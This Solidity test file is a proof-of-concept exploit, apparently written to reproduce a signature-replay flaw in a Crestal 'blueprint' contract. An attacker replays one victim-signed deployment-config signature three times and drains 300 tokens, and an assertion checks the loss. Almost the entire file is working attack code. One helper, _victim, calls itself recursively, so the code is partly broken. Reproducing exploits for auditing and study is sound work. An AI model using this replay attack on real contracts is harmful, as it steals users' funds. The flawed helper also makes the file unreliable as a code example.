// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9101_L04_r1 is ExhibitHarness {
    address internal victim;
    address internal attacker;
    address internal worker;
    uint256 internal constant VICTIM_PK = 0xB0B;
    bytes32 internal projId;
    bytes32 internal reqId;
    string internal constant CONFIG = "updatedConfig";
    string internal constant SERVER = "app.crestal.network";

    function exploit() internal override {
        victim = vm.addr(VICTIM_PK);
        attacker = address(0xBAD);
        worker = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);
        projId = bytes32(uint256(0x1234));

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setupPayment();
        _victimCreatesAgent();
        _workerPicksUp();

        bytes memory sig = _signConfig();
        uint256 beforeBal = mockToken.balanceOf(victim);

        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), projId, reqId, CONFIG, sig);
        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), projId, reqId, CONFIG, sig);
        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), projId, reqId, CONFIG, sig);

        uint256 afterBal = mockToken.balanceOf(victim);
        assertEq(beforeBal - afterBal, 300e18, "replay did not drain victim");
    }

    function _victim(address v) internal {
        _victim(v);
    }

    function _setupPayment() internal {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _victimCreatesAgent() internal {
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.prank(victim);
        reqId = blueprint.createAgentWithToken(projId, "proposal", address(0), "server", address(mockToken));
    }

    function _workerPicksUp() internal {
        vm.prank(worker);
        blueprint.submitDeploymentRequest(projId, reqId);
    }

    function _signConfig() internal view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projId, CONFIG, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        return abi.encodePacked(r, s, v);
    }
}
